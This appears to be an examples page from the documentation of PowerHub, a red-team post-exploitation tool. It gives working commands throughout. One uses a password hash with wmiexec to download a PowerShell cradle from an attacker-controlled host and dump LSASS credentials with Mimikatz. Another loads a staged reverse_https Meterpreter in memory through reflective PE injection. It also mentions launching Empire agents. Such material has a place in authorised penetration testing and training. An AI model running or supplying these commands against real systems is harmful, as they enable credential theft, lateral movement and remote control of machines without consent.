# Examples

## Running Mimikatz on a remote system

One nice application is, for example, the case where you have obtained some
local administrator password hash and want to move laterally. This dumps the
LSASS creds with [Mimikatz](https://github.com/gentilkiwi/mimikatz) via [Impacket](https://github.com/SecureAuthCorp/impacket)'s `wmiexec.py`:

```
wmiexec.py -hashes :deadbeef0000000000000000deadbeef \
    ./administrator@10.0.1.4  \
    'powershell -c "$K=new-object net.webclient;IEX $K.downloadstring(\"http://10.0.100.13:8000/0\"); ghm Mimikatz; Invoke-Mimikatz | pth -Name mimikatz.txt "'
```

## Meterpreter

Let's say you want to execute a meterpreter in memory, then you do this after placing `meterpreter.exe` in `$XDG_DATA_HOME/powerhub/modules/exe` (don't forget to reload the modules!):

```
PS C:\Users\pentestuser> $K=new-object net.webclient;IEX $K.downloadstring("http://10.0.100.13:8000/0");
PS C:\Users\pentestuser> ghm ReflectivePEInjection; ghm meterpreter.exe|re
```

It should be a staged Meterpreter to keep the binary sufficiently small. I usually use `windows/x64/meterpreter/reverse_https`.

## Empire

Add an Empire launcher to the clipboard, then choose the corresponding clipboard ID as "Clip-Exec" in the PowerHub cradle builder.